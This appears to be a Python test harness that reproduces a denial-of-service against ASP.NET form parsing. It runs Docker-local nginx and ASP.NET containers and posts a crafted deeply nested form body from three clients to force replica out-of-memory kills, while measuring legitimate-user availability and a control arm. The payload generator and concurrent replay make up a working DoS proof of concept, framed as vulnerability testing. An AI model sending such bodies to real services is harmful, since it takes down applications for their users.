#!/usr/bin/env python3
"""H12 round-3 real-LB fleet arm on a public x64 runner (inert, loopback/docker-local only).

Two-hop real reverse-proxy chain (edge nginx -> internal nginx -> 3 app replicas from the OFFICIAL
aspnet runtime image, stock config), a hostile 803-byte index-less form POST replayed from 3 clients,
and a separate legitimate-user probe through the same edge LB. Records per-hop access-log receipts,
replica OOMKilled/exit state, user availability before/during/after, and attacker outcomes.

Also a differential control fleet (512 MiB replicas + the smaller 670-byte body) that must survive.

Inert synthetic form bodies only; no secrets; containers are removed in a finally block.
"""
import argparse
import hashlib
import json
import os
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request

IMAGES = {"11.0.1": "mcr.microsoft.com/dotnet/aspnet:11.0.1",
          "10.0.16": "mcr.microsoft.com/dotnet/aspnet:10.0.16"}
NGINX = "nginx:1.27-alpine"
NET = "r3net"
PFX = "r3-h12w10"


def sh(args, timeout=300, check=False):
    r = subprocess.run(args, capture_output=True, text=True, timeout=timeout)
    if check and r.returncode != 0:
        raise RuntimeError("cmd failed: %s\n%s\n%s" % (args, r.stdout, r.stderr))
    return r


def docker(*args, timeout=300):
    return sh(["docker"] + list(args), timeout=timeout)


def bsha(b):
    return hashlib.sha256(b.encode() if isinstance(b, str) else b).hexdigest()


def body_n(depth, n, root="r", leaf="b"):
    parts = []
    for j in range(depth + 1):
        parts += ["%s%s=v" % (root, ".a" * j)] * n
    parts.append("%s%s.%s=n" % (root, ".a" * depth, leaf))
    return "&".join(parts)


def http(port, path, data=None, timeout=300):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    hdrs = {"Content-Type": "application/x-www-form-urlencoded"} if data is not None else {}
    req = urllib.request.Request("http://127.0.0.1:%d%s" % (port, path),
                                 data=data.encode() if isinstance(data, str) else data,
                                 method="POST" if data is not None else "GET", headers=hdrs)
    t0 = time.time()
    try:
        with opener.open(req, timeout=timeout) as r:
            return r.status, r.read().decode(errors="replace"), time.time() - t0
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace"), time.time() - t0
    except Exception as e:
        return None, "CONNERR:%s:%s" % (type(e).__name__, e), time.time() - t0


def wait_ready(port, timeout=120):
    deadline = time.time() + timeout
    while time.time() < deadline:
        st, _, _ = http(port, "/healthz", timeout=3)
        if st == 200:
            return True
        time.sleep(0.3)
    return False


def cid(name):
    r = docker("ps", "-aq", "--filter", "name=^%s$" % name)
    return r.stdout.strip()


def cleanup():
    for c in docker("ps", "-aq", "--filter", "name=%s" % PFX).stdout.split():
        docker("rm", "-f", c, timeout=60)
    for n in docker("network", "ls", "-q", "--filter", "name=%s" % NET).stdout.split():
        docker("network", "rm", n, timeout=60)


def write_nginx_conf(work, hop, upstream_targets, listen=8080):
    ups = "".join("    server %s:8080;\n" % t for t in upstream_targets)
    path = os.path.join(work, "nginx-%s.conf" % hop)
    with open(path, "w") as f:
        f.write(
            "log_format r3fmt '$time_iso8601 hop=%s status=$status req_time=$request_time "
            "up_time=$upstream_response_time up_addr=$upstream_addr bytes=$body_bytes_sent';\n"
            "upstream r3_up { \n%s}\n"
            "server {\n"
            "  listen %d;\n"
            "  access_log /var/log/nginx/access.log r3fmt;\n"
            "  location / {\n"
            "    proxy_pass http://r3_up;\n"
            "    proxy_http_version 1.1;\n"
            "    proxy_set_header Connection \"\";\n"
            "  }\n"
            "}\n" % (hop, ups, listen))
    return path


def start_fleet(pub, train, mem, label):
    work = os.path.join(os.environ["R3_OUT"], "fleet-%s" % label)
    os.makedirs(work, exist_ok=True)
    image = IMAGES[train]
    rnames = ["%s-%s-r%d" % (PFX, label, i) for i in (1, 2, 3)]
    diag = []
    pub = os.path.abspath(pub)
    diag.append("pub_dir=%s exists=%s files=%d" % (pub, os.path.isdir(pub),
                                                   len(os.listdir(pub)) if os.path.isdir(pub) else -1))
    for rn in rnames:
        r = docker("create", "--name", rn, "--network", NET, "--memory", mem, "--memory-swap", mem,
                   "--cpus", "1", "-w", "/app",
                   "-e", "ASPNETCORE_URLS=http://0.0.0.0:8080",
                   "-e", "ASPNETCORE_ENVIRONMENT=Production",
                   image, "dotnet", "/app/CellH12R3.dll", timeout=180)
        diag.append("create %s rc=%d err=%r" % (rn, r.returncode, (r.stderr or "")[-400:]))
        cp = docker("cp", pub + "/.", rn + ":/app", timeout=180)
        diag.append("cp %s rc=%d err=%r" % (rn, cp.returncode, (cp.stderr or "")[-400:]))
        st = docker("start", rn, timeout=180)
        diag.append("start %s rc=%d out=%r err=%r" % (rn, st.returncode, st.stdout[-200:], st.stderr[-300:]))
    time.sleep(4)
    ps = docker("ps", "-a", "--no-trunc", "--format", "{{.Names}} {{.Status}} {{.Image}}", timeout=60)
    diag.append("docker_ps_all:\n" + ps.stdout)
    for rn in rnames:
        lg = docker("logs", "--tail", "60", rn, timeout=60)
        diag.append("logs %s stdout=%r stderr=%r" % (rn, lg.stdout[-1200:], lg.stderr[-400:]))
    inner_conf = write_nginx_conf(work, "inner", rnames)
    edge_conf = write_nginx_conf(work, "edge", ["%s-inner" % PFX])
    docker("run", "-d", "--name", "%s-%s-inner" % (PFX, label), "--network", NET,
           "-v", "%s:/etc/nginx/conf.d/default.conf:ro" % inner_conf, NGINX, timeout=180)
    docker("run", "-d", "--name", "%s-%s-edge" % (PFX, label), "--network", NET,
           "-p", "18080:8080",
           "-v", "%s:/etc/nginx/conf.d/default.conf:ro" % edge_conf, NGINX, timeout=180)
    ok = wait_ready(18080, timeout=90)
    if not ok:
        ps = docker("ps", "-a", "--format", "{{.Names}} {{.Status}}", timeout=60)
        diag.append("docker_ps_at_failure:\n" + ps.stdout)
        for rn in rnames:
            lg = docker("logs", "--tail", "80", rn, timeout=60)
            diag.append("at_failure_logs %s stdout=%r stderr=%r" % (rn, lg.stdout[-1600:], lg.stderr[-400:]))
        for c in ("%s-%s-edge" % (PFX, label), "%s-%s-inner" % (PFX, label)):
            lg = docker("logs", "--tail", "40", c, timeout=60)
            diag.append("at_failure_nginx %s stdout=%r" % (c, lg.stdout[-1200:]))
    return {"work": work, "rnames": rnames, "edge": "%s-%s-edge" % (PFX, label),
            "inner": "%s-%s-inner" % (PFX, label), "image": image, "mem": mem,
            "ready": ok, "label": label, "diag": diag}


def inspect_replicas(fleet):
    out = []
    for rn in fleet["rnames"]:
        r = docker("inspect", "-f",
                   "{{.State.Status}} {{.State.ExitCode}} {{.State.OOMKilled}} {{.RestartCount}} "
                   "{{.State.Error}}", rn)
        out.append({"name": rn, "state": r.stdout.strip()})
    return out


def user_probe(n=10, timeout=30):
    rows = []
    for _ in range(n):
        st, _, w = http(18080, "/healthz", timeout=timeout)
        rows.append({"http": st, "ms": round(w * 1000, 1)})
        time.sleep(0.1)
    return rows


def run_fleet_arm(pub, train, mem, label, attack_body, attack_count=3, attack_timeout=300):
    rec = {"label": label, "train": train, "replica_mem": mem, "attack_bytes": len(attack_body.encode()),
           "attack_sha256": bsha(attack_body), "attack_value_count": attack_body.count("="),
           "attack_clients": attack_count, "phase": "start"}
    fleet = start_fleet(pub, train, mem, label)
    rec["fleet"] = {k: fleet[k] for k in ("image", "mem", "ready", "rnames")}
    rec["fleet_diag"] = fleet.get("diag")
    if not fleet["ready"]:
        rec["phase"] = "FLEET_NOT_READY"
        rec["app_logs"] = {rn: docker("logs", "--tail", "40", rn).stdout for rn in fleet["rnames"]}
        rec["nginx_logs"] = {c: docker("logs", "--tail", "20", c).stdout
                             for c in (fleet["edge"], fleet["inner"])}
        return rec
    rec["user_before"] = user_probe(10)
    rec["phase"] = "attack"
    results = []
    lock = threading.Lock()
    t_attack = time.time()

    def attacker(i):
        st, txt, w = http(18080, "/c9", data=attack_body, timeout=attack_timeout)
        with lock:
            results.append({"client": i, "http": st, "wall_s": round(w, 2),
                            "body_head": txt[:200] if txt else ""})

    ths = [threading.Thread(target=attacker, args=(i + 1,)) for i in range(attack_count)]
    during = []
    stop = threading.Event()

    def sampler():
        while not stop.is_set():
            st, _, w = http(18080, "/healthz", timeout=5)
            during.append({"t": round(time.time() - t_attack, 1), "http": st, "ms": round(w * 1000, 1)})
            time.sleep(0.2)
    samp = threading.Thread(target=sampler, daemon=True)
    for t in ths:
        t.start()
    samp.start()
    for t in ths:
        t.join()
    t_done = time.time() - t_attack
    stop.set()
    samp.join(timeout=10)
    rec["attack"] = {"results": results, "attack_window_s": round(t_done, 1),
                     "user_samples_during": during}
    rec["replicas_after_attack"] = inspect_replicas(fleet)
    rec["user_after"] = user_probe(20)
    rec["nginx_logs"] = {c: docker("logs", fleet[c]).stdout[-8000:]
                         for c in ("edge", "inner")}
    rec["app_logs"] = {rn: docker("logs", rn).stdout[-3000:] for rn in fleet["rnames"]}
    rec["phase"] = "done"
    return rec


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--pub", required=True)
    ap.add_argument("--train", default="11.0.1")
    ap.add_argument("--out", default="out")
    ap.add_argument("--only", default="")
    args = ap.parse_args()
    os.environ["R3_OUT"] = args.out
    os.makedirs(args.out, exist_ok=True)
    c9 = body_n(9, 6)
    c8 = body_n(8, 5)
    docker_ver = docker("version", "--format", "{{.Server.Version}}", timeout=60).stdout.strip()
    summary = {"pub": args.pub, "train": args.train, "docker_server": docker_ver, "c9_bytes": len(c9.encode()),
               "c9_sha256": bsha(c9), "c8_bytes": len(c8.encode()), "c8_sha256": bsha(c8),
               "started": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "arms": {}}
    try:
        cleanup()
        docker("network", "create", NET, timeout=60)
        docker("pull", "-q", IMAGES[args.train], timeout=300)
        docker("pull", "-q", NGINX, timeout=300)
        if not args.only or "kill" in args.only:
            try:
                rec = run_fleet_arm(args.pub, args.train, "128m", "kill", c9, attack_count=3)
                summary["arms"]["kill-128m-c9-3clients"] = rec
                print("FLEET_RESULT arm=kill-128m-c9-3clients train=%s replicas=%s" %
                      (args.train, json.dumps([r["state"] for r in rec.get("replicas_after_attack", [])])),
                      flush=True)
                print("FLEET_USER arm=kill before=%s during_ok=%d/%d after_ok=%d/%d" % (
                    [r["http"] for r in rec.get("user_before", [])],
                    sum(1 for r in rec.get("user_samples_during", []) if r["http"] == 200),
                    len(rec.get("user_samples_during", [])),
                    sum(1 for r in rec.get("user_after", []) if r["http"] == 200),
                    len(rec.get("user_after", []))), flush=True)
            finally:
                cleanup()
                docker("network", "create", NET, timeout=60)
        if not args.only or "control" in args.only:
            try:
                rec = run_fleet_arm(args.pub, args.train, "512m", "control", c8, attack_count=3)
                summary["arms"]["control-512m-c8-3clients"] = rec
                print("FLEET_RESULT arm=control-512m-c8-3clients train=%s replicas=%s" %
                      (args.train, json.dumps([r["state"] for r in rec.get("replicas_after_attack", [])])),
                      flush=True)
                print("FLEET_USER arm=control before=%s during_ok=%d/%d after_ok=%d/%d" % (
                    [r["http"] for r in rec.get("user_before", [])],
                    sum(1 for r in rec.get("user_samples_during", []) if r["http"] == 200),
                    len(rec.get("user_samples_during", [])),
                    sum(1 for r in rec.get("user_after", []) if r["http"] == 200),
                    len(rec.get("user_after", []))), flush=True)
            finally:
                cleanup()
    finally:
        cleanup()
        summary["finished"] = time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime())
        with open(os.path.join(args.out, "fleet-%s.json" % args.train), "w") as f:
            json.dump(summary, f, indent=1)
        print("FLEET_SUMMARY_WRITTEN train=%s" % args.train, flush=True)


if __name__ == "__main__":
    sys.exit(main())
